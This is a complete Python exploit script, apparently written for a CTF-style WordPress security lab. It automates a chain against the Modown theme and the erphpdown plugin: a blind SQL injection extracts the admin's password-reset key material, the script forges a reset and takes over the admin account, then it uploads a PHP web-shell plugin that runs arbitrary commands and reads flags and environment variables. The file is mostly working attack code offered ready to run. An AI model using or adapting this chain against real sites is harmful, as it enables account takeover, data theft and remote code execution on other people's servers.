#!/usr/bin/env python3
"""
One-click exploit for WP CMS 2 Security Lab.

Chain:
  1. Register a low-privileged WordPress user (open Modown registration).
  2. Trigger password reset for the admin account.
  3. Blind-SQLi via erphpdown epd_r64 to extract:
       - wp_users.user_activation_key for the admin
       - wp_options.Modown (custom login_password_key salt)
  4. Compute reset_key = md5(salt + user_activation_key).
  5. Reset the admin password and login to /wp-admin/.
  6. Upload a temporary plugin for command execution.
  7. Read /kube_F1ag_WP_h3re and FLAG from the environment.

Usage:
    python exp.py
    python exp.py --url http://target --admin labadmin --workers 24
    python exp.py --keep-shell
"""

import argparse
import base64
import hashlib
import io
import re
import secrets
import sys
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor

import requests

DEFAULT_BASE = ""
DEFAULT_ADMIN = "labadmin"
DEFAULT_WORKERS = 20
DEFAULT_SALT = "M2O7B4A8N5T9U0"
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36"
)


def log(stage, message):
    print(f"[{stage}] {message}", flush=True)


def make_session():
    session = requests.Session()
    session.headers.update({"User-Agent": USER_AGENT})
    return session


def request_retry(session, method, url, attempts=6, timeout=20, **kwargs):
    """HTTP request with retries for transient 502/503/504 and DB connection errors."""
    last_error = None
    for attempt in range(attempts):
        try:
            response = session.request(method, url, timeout=timeout, **kwargs)
            if response.status_code in (502, 503, 504):
                last_error = f"HTTP {response.status_code}"
                time.sleep(0.8 + 0.4 * attempt)
                continue
            if response.status_code == 500:
                body_lower = response.text.lower()
                if "database connection" in body_lower or "error establishing" in body_lower:
                    last_error = "database connection error"
                    time.sleep(0.8 + 0.4 * attempt)
                    continue
            return response
        except requests.RequestException as exc:
            last_error = str(exc)
            time.sleep(0.8 + 0.4 * attempt)

    raise RuntimeError(
        f"{method} {url} failed after {attempts} attempts: {last_error}"
    )


def login(session, base, username, password):
    request_retry(session, "GET", base + "/login/")
    response = request_retry(
        session,
        "POST",
        base + "/wp-content/themes/modown/action/login.php",
        data={
            "log": username,
            "pwd": password,
            "cpt": "",
            "action": "mobantu_login",
        },
    )
    if response.text.strip() != "1":
        raise RuntimeError(
            f"login failed for {username}: HTTP {response.status_code}, "
            f"body={response.text[:300]!r}"
        )


def register_user(base):
    username = "exp" + secrets.token_hex(4)
    email = username + "@example.com"
    password = "Exp#" + secrets.token_hex(8) + "7!"
    session = make_session()

    response = request_retry(
        session,
        "POST",
        base + "/wp-content/themes/modown/action/login.php",
        data={
            "user_register": username,
            "user_email": email,
            "password": password,
            "captcha": "",
            "action": "mobantu_register",
        },
    )
    if response.text.strip() != "1":
        raise RuntimeError(
            f"registration failed: HTTP {response.status_code}, "
            f"body={response.text[:300]!r}"
        )

    cookie_names = {cookie.name for cookie in session.cookies}
    if not any(name.startswith("wordpress_logged_in_") for name in cookie_names):
        log("AUTH", "registration did not set a login cookie; logging in manually")
        login(session, base, username, password)

    log("AUTH", f"registered and logged in as {username}")
    return session, username, email, password


def trigger_password_reset(base, admin_user):
    session = make_session()
    response = request_retry(
        session,
        "GET",
        base + "/login/",
        params={"action": "password"},
    )
    match = re.search(r'id="security"[^>]*value="([^"]+)"', response.text)
    if not match:
        raise RuntimeError("failed to find security nonce on password reset page")

    nonce = match.group(1)
    response = request_retry(
        session,
        "POST",
        base + "/wp-content/themes/modown/action/login.php",
        data={
            "passname": admin_user,
            "security": nonce,
            "action": "password",
        },
    )
    body = response.text.strip()
    log("RESET", f"trigger response HTTP {response.status_code}: {body[:120]!r}")
    if response.status_code != 200:
        raise RuntimeError("failed to trigger admin password reset")


class EpdOracle:
    """Boolean error oracle for erphpdown epd_r64 SQL injection."""

    def __init__(self, base, cookies, workers):
        self.base = base.rstrip("/")
        self.cookies = dict(cookies)
        self.workers = workers
        self.local = threading.local()

    def _session(self):
        session = getattr(self.local, "session", None)
        if session is None:
            session = make_session()
            session.cookies.update(self.cookies)
            self.local.session = session
        return session

    def oracle(self, condition):
        if "-" in condition:
            raise ValueError(
                "SQL condition contains '-', which breaks epd_r64 explode('-')"
            )

        raw = (
            "x',IF((%s),1,(SELECT 1 UNION SELECT 2)),3,4)#-10-%d"
            % (condition, int(time.time()))
        )
        payload = base64.b64encode(raw.encode()).decode()
        last_error = None

        for attempt in range(10):
            try:
                response = self._session().get(
                    self.base + "/",
                    params={"epd_r64": payload, "ice_type": "1"},
                    timeout=20,
                )
            except requests.RequestException as exc:
                last_error = str(exc)
                time.sleep(0.3 + 0.2 * attempt)
                continue

            if response.status_code == 200:
                return True
            if response.status_code == 500:
                text_lower = response.text.lower()
                if (
                    "database connection" in text_lower
                    or "error establishing" in text_lower
                ):
                    last_error = "database connection error"
                    time.sleep(0.6 + 0.3 * attempt)
                    continue
                return False

            last_error = f"HTTP {response.status_code}"
            time.sleep(0.3 + 0.2 * attempt)

        raise RuntimeError(f"oracle failed after retries: {last_error}; cond={condition}")

    def length_of(self, expression, upper_bound=512):
        low = 0
        high = upper_bound
        while low < high:
            mid = (low + high) // 2
            if self.oracle(f"(SELECT LENGTH(({expression})))>{mid}"):
                low = mid + 1
            else:
                high = mid
        return low

    def extract_many(self, expressions):
        """
        Extract several ASCII scalar expressions in parallel.

        expressions: dict[name] = SQL scalar expression (no hyphens).
        """
        lengths = {}
        for name, expression in expressions.items():
            length = self.length_of(expression)
            lengths[name] = length
            log("SQLI", f"{name}: length={length}")

        states = {}
        for name, expression in expressions.items():
            length = lengths[name]
            states[name] = {
                "expression": expression,
                "low": [0] * length,
                "high": [127] * length,
            }

        total = sum(lengths.values())
        if total == 0:
            return {name: "" for name in expressions}

        rounds = 7  # ASCII 0..127
        with ThreadPoolExecutor(max_workers=self.workers) as pool:
            for round_index in range(rounds):
                tasks = []
                for name, state in states.items():
                    for index in range(len(state["low"])):
                        if state["low"][index] < state["high"][index]:
                            mid = (state["low"][index] + state["high"][index]) // 2
                            condition = (
                                f"(SELECT ASCII(SUBSTRING("
                                f"({state['expression']}),{index + 1},1)))>{mid}"
                            )
                            tasks.append((name, index, mid, condition))

                if not tasks:
                    break

                results = list(
                    pool.map(
                        lambda task: (
                            task[0],
                            task[1],
                            task[2],
                            self.oracle(task[3]),
                        ),
                        tasks,
                    )
                )
                for name, index, mid, is_true in results:
                    state = states[name]
                    if is_true:
                        state["low"][index] = mid + 1
                    else:
                        state["high"][index] = mid

                fixed = sum(
                    sum(
                        1
                        for low_value, high_value in zip(state["low"], state["high"])
                        if low_value == high_value
                    )
                    for state in states.values()
                )
                log("SQLI", f"round {round_index + 1}/{rounds} fixed {fixed}/{total}")

        return {
            name: "".join(chr(value) for value in state["low"])
            for name, state in states.items()
        }


def parse_salt(option_value):
    if not option_value:
        log("SALT", "Modown option is empty; falling back to default salt")
        return DEFAULT_SALT

    match = re.search(r'login_password_key";s:\d+:"([^"]+)"', option_value)
    if match:
        return match.group(1)

    if re.fullmatch(r"[0-9a-fA-F]{16,}", option_value.strip()):
        return option_value.strip()

    match = re.search(r"[0-9a-fA-F]{32,}", option_value)
    if match:
        return match.group(0)

    log("SALT", f"could not parse custom salt from option={option_value!r}; using default")
    return DEFAULT_SALT


def reset_admin_password(base, admin_user, reset_key, new_password):
    session = make_session()
    response = request_retry(
        session,
        "GET",
        base + "/login/",
        params={
            "action": "reset_password",
            "key": reset_key,
            "login": admin_user,
        },
    )

    if "resetform" not in response.text or "resetpass" not in response.text:
        raise RuntimeError(
            f"reset key rejected: HTTP {response.status_code}, "
            f"len={len(response.content)}, body={response.text[:300]!r}"
        )

    security_match = re.search(
        r'id="security"[^>]*value="([^"]+)"', response.text
    )
    resetkey_match = re.search(
        r'id="resetkey"[^>]*value="([^"]+)"', response.text
    )
    user_match = re.search(
        r'id="user_login"[^>]*value="([^"]+)"', response.text
    )

    if not security_match or not resetkey_match:
        raise RuntimeError("failed to parse reset form inputs")

    security = security_match.group(1)
    resetkey = resetkey_match.group(1)
    username = user_match.group(1) if user_match else admin_user

    response = request_retry(
        session,
        "POST",
        base + "/wp-content/themes/modown/action/login.php",
        data={
            "resetpass": new_password,
            "key": resetkey,
            "username": username,
            "security": security,
            "action": "reset",
        },
    )
    if response.text.strip() != "1":
        raise RuntimeError(
            f"password reset POST failed: HTTP {response.status_code}, "
            f"body={response.text[:300]!r}"
        )

    log("RESET", f"password for {username} changed successfully")


def admin_login(base, username, password):
    session = make_session()
    login(session, base, username, password)

    response = request_retry(session, "GET", base + "/wp-admin/")
    if (
        "wp-admin-bar" not in response.text
        and 'id="wpadminbar"' not in response.text
    ):
        raise RuntimeError(
            f"admin login verification failed: HTTP {response.status_code}, "
            f"url={response.url}"
        )

    log(
        "ADMIN",
        f"logged in as {username}; /wp-admin/ HTTP {response.status_code}, "
        f"{len(response.content)} bytes",
    )
    return session


def build_plugin_zip(plugin_slug):
    php_code = f"""<?php
/**
 * Plugin Name: {plugin_slug}
 */
if (isset($_GET['c'])) {{
    echo "PWNOK\\n";
    system($_GET['c']);
}}
"""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(f"{plugin_slug}/{plugin_slug}.php", php_code)
    return buffer.getvalue()


def upload_plugin(admin_session, base, plugin_slug, zip_bytes):
    response = request_retry(
        admin_session,
        "GET",
        base + "/wp-admin/plugin-install.php",
        params={"tab": "upload"},
    )

    form_match = re.search(
        r'<form[^>]+action=["\'][^"\']*update\.php\?action=upload-plugin[^"\']*["\'][^>]*>(.*?)</form>',
        response.text,
        re.S | re.I,
    )
    scope = form_match.group(1) if form_match else response.text

    nonce_match = re.search(
        r'name=["\']_wpnonce["\'][^>]*value=["\']([^"\']+)', scope
    )
    if not nonce_match:
        nonce_match = re.search(
            r'value=["\']([^"\']+)["\'][^>]*name=["\']_wpnonce["\']', scope
        )
    if not nonce_match:
        raise RuntimeError("failed to find plugin upload nonce")

    upload_nonce = nonce_match.group(1)
    response = request_retry(
        admin_session,
        "POST",
        base + "/wp-admin/update.php",
        params={"action": "upload-plugin"},
        data={
            "_wpnonce": upload_nonce,
            "install-plugin-submit": "Install Now",
        },
        files={
            "pluginzip": (
                f"{plugin_slug}.zip",
                zip_bytes,
                "application/zip",
            )
        },
    )

    if response.status_code != 200:
        raise RuntimeError(
            f"plugin upload failed: HTTP {response.status_code}, "
            f"body={response.text[:300]!r}"
        )

    log("RCE", f"uploaded temporary plugin {plugin_slug}")


def shell_request(base, plugin_slug, command):
    shell_url = (
        f"{base}/wp-content/plugins/{plugin_slug}/{plugin_slug}.php"
    )
    session = make_session()
    return request_retry(
        session,
        "GET",
        shell_url,
        params={"c": command},
        attempts=5,
        timeout=15,
    )


def cleanup_plugin(base, plugin_slug):
    plugin_dir = f"/var/www/html/wp-content/plugins/{plugin_slug}"
    try:
        response = shell_request(
            base,
            plugin_slug,
            f"rm -rf {plugin_dir}",
        )
        log("CLEANUP", f"requested removal of {plugin_dir} (HTTP {response.status_code})")
    except Exception as exc:
        log("CLEANUP", f"warning: cleanup failed: {exc}")


def find_flag(base, plugin_slug):
    response = shell_request(
        base,
        plugin_slug,
        "cat /kube_F1ag_WP_h3re 2>/dev/null; echo; env 2>/dev/null",
    )
    match = re.search(r"flag\{[^}\r\n]+\}", response.text)
    if match:
        return match.group(0)

    for command in (
        "cat /flag 2>/dev/null",
        "cat /flag.txt 2>/dev/null",
        "cat /app/flag.txt 2>/dev/null",
    ):
        response = shell_request(base, plugin_slug, command)
        match = re.search(r"flag\{[^}\r\n]+\}", response.text)
        if match:
            return match.group(0)

    raise RuntimeError(
        f"flag not found in command output: {response.text[:1000]!r}"
    )


def main():
    parser = argparse.ArgumentParser(
        description="One-click exploit for WP CMS 2 Security Lab"
    )
    parser.add_argument(
        "--url",
        default=DEFAULT_BASE,
        help=f"target base URL (default: {DEFAULT_BASE})",
    )
    parser.add_argument(
        "--admin",
        default=DEFAULT_ADMIN,
        help=f"admin username (default: {DEFAULT_ADMIN})",
    )
    parser.add_argument(
        "--workers",
        type=int,
        default=DEFAULT_WORKERS,
        help=f"SQLi extraction threads (default: {DEFAULT_WORKERS})",
    )
    parser.add_argument(
        "--keep-shell",
        action="store_true",
        help="do not remove the uploaded temporary plugin shell",
    )
    args = parser.parse_args()

    base = args.url.rstrip("/")
    print("=" * 72)
    print(f"[*] Target : {base}")
    print(f"[*] Admin  : {args.admin}")
    print("=" * 72, flush=True)

    probe_session, probe_user, probe_email, probe_password = register_user(base)

    trigger_password_reset(base, args.admin)

    oracle = EpdOracle(
        base,
        probe_session.cookies.get_dict(),
        args.workers,
    )

    if not oracle.oracle("1=1"):
        raise RuntimeError("SQLi self-test failed: 1=1 did not return HTTP 200")
    if oracle.oracle("1=2"):
        raise RuntimeError("SQLi self-test failed: 1=2 did not return HTTP 500")
    log("SQLI", "boolean oracle self-test passed (200=true, 500=false)")

    extracted = oracle.extract_many(
        {
            "activation_key": (
                "SELECT user_activation_key FROM wp_users "
                f"WHERE user_login='{args.admin}' LIMIT 1"
            ),
            "modown_option": (
                "SELECT option_value FROM wp_options "
                "WHERE option_name='Modown' LIMIT 1"
            ),
        }
    )

    activation_key = extracted["activation_key"]
    modown_option = extracted["modown_option"]

    if not activation_key:
        log("RESET", "activation key is empty; retrying password reset trigger")
        trigger_password_reset(base, args.admin)
        activation_key = oracle.extract_many(
            {
                "activation_key": (
                    "SELECT user_activation_key FROM wp_users "
                    f"WHERE user_login='{args.admin}' LIMIT 1"
                )
            }
        )["activation_key"]

    if not activation_key:
        raise RuntimeError("extracted empty user_activation_key")

    salt = parse_salt(modown_option)
    reset_key = hashlib.md5((salt + activation_key).encode()).hexdigest()

    log("RESET", f"user_activation_key = {activation_key}")
    log("RESET", f"custom salt        = {salt}")
    log("RESET", f"computed reset_key = {reset_key}")

    new_admin_password = "Exp#" + secrets.token_hex(8) + "9!"
    reset_admin_password(base, args.admin, reset_key, new_admin_password)
    admin_session = admin_login(base, args.admin, new_admin_password)

    plugin_slug = "wpflag" + secrets.token_hex(4)
    plugin_zip = build_plugin_zip(plugin_slug)
    shell_url = (
        f"{base}/wp-content/plugins/{plugin_slug}/{plugin_slug}.php"
    )
    uploaded = False

    try:
        upload_plugin(admin_session, base, plugin_slug, plugin_zip)
        uploaded = True

        check = shell_request(base, plugin_slug, "id")
        if "PWNOK" not in check.text or "uid=" not in check.text:
            raise RuntimeError(
                f"uploaded plugin shell failed: HTTP {check.status_code}, "
                f"body={check.text[:300]!r}"
            )
        log("RCE", "shell check: " + " | ".join(check.text.strip().splitlines()))

        flag = find_flag(base, plugin_slug)

        print()
        print("=" * 72)
        print(f"[SUCCESS] Flag: {flag}")
        print(f"[INFO] Admin user: {args.admin}")
        print(f"[INFO] New admin password: {new_admin_password}")
        print(f"[INFO] Probe user: {probe_user} / {probe_password}")
        if args.keep_shell:
            print(f"[INFO] Shell kept at: {shell_url}")
        print("=" * 72, flush=True)
        return 0
    finally:
        if uploaded and not args.keep_shell:
            cleanup_plugin(base, plugin_slug)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] interrupted", file=sys.stderr)
        sys.exit(130)
